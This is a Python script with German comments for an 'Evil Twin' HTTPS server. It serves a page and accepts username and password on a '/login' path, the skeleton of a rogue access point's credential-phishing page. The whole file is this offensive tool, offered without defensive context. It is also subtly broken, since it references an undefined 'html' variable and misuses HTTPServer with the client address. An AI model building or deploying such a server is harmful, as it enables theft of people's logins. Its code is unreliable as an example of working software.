import socket
import ssl
import http.server
import urllib.parse

# Konfiguration
hostname = '0.0.0.0'
port = 443
ssl_cert = 'evil_twin.crt'
ssl_key = 'evil_twin.key'

class EvilTwinHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        parsed_path = urllib.parse.urlparse(self.path)
        query = urllib.parse.parse_qs(parsed_path.query)
        
        # Simuliere eine erfolgreiche Anmeldung
        if parsed_path.path == '/login' and 'username' in query and 'password' in query:
            self.send_response(302)
            self.send_header('Location', '/')
            self.end_headers()
            self.wfile.write(b"Login erfolgreich! Weiter zur Startseite.")
            return

        # Zeige die Startseite an
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(html.encode('utf-8'))

if __name__ == '__main__':
    context = ssl.SSLContext(ssl.PROTOCOL_TLSv1_2)
    context.load_cert_chain(ssl_cert, ssl_key)
    
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind((hostname, port))
        sock.listen(5)
        print(f"Evil Twin Server läuft auf https://{hostname}:{port}")
        
        while True:
            conn, addr = sock.accept()
            with context.wrap_socket(conn, server_side=True) as ssl_conn:
                httpd = http.server.HTTPServer(addr, EvilTwinHandler)
                httpd.socket = ssl_conn
                httpd.handle_request()